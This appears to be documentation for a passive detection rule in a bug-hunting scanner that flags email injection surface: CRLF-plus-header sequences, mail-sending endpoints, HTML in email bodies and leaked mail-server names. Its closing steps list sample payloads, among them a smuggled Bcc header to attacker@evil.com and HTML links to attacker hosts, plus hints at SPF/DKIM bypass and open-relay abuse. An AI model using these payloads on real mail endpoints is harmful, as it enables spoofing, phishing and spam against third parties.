# Email Injection Surface

**ID:** `hunt-email-injection-surface`
**Category:** Injection
**Kind:** Passive
**Colour:** `#f97316`

## What it detects

Identifies email injection attack surface by detecting SMTP header injection sequences in requests, email-triggering endpoints with mail parameters, HTML tags in email request bodies, leaked mail infrastructure references in responses, and POST endpoints with mail-related parameters. These signals indicate opportunities for email header injection, HTML email injection, spoofing, and mail relay abuse.

## Detection criteria

- CRLF/LF sequences (`%0d%0a` or `%0a`) followed by SMTP header names (`Bcc`, `Cc`, `From`, `Subject`, `Reply-To`, `To`) in query string or request body
- POST/PUT requests to email-triggering paths (`/invite`, `/register`, `/signup`, `/contact`, `/notify`, `/subscribe`, `/forgot`, `/share`, `/send-email`, `/feedback`, `/referral`, `/reset-password`, `/verify`, `/welcome`, `/newsletter`, `/unsubscribe`, `/opt-in`) containing email-related parameters (`email`, `to`, `recipient`, `mail_to`, `send_to`, `from`, `reply_to`, `subject`, `message`, `body`)
- HTML tags (`<b>`, `<i>`, `<img>`, `<iframe>`, `<a href>`, `<meta http-equiv>`, `<script>`, `<style>`, `<link>`, `<body>`, `<html>`) in the body of POST/PUT requests to email endpoints
- Response body containing MX/SMTP server references: `iphmx.com`, `smtp.office365.com`, `protection.outlook.com`, `aspmx.l.google.com`, `smtp.sendgrid.net`, `smtp.mailgun.org`, `smtp.amazonaws.com`, `mimecast.com`
- POST requests containing mail-related parameters: `smtp`, `mail`, `send_email`, `sendmail`, `send_message`, `mailer`, `email_body`, `email_subject`, `mail_from`, `mail_to`

## Signal output

- **Title:** `DETECT: SMTP Header Injection Attempt in Request`
- **Reporter:** `openhunt-detect`
- **Dedup:** `detect:hunt-email-injection-surface:<host>:<path>:<slug>`

## False positive rate

Low

## Next steps

- Test email parameters with SMTP header injection payloads: `victim@test.com%0d%0aBcc:attacker@evil.com`
- If HTML emails are sent, test with `<img src=https://attacker.com/track>` for email tracking or `<a href=https://evil.com>Click</a>` for phishing
- Use leaked mail infrastructure details to craft targeted SPF/DKIM bypass attacks
- Test mail-sending endpoints for open relay behavior by attempting to send to arbitrary recipients
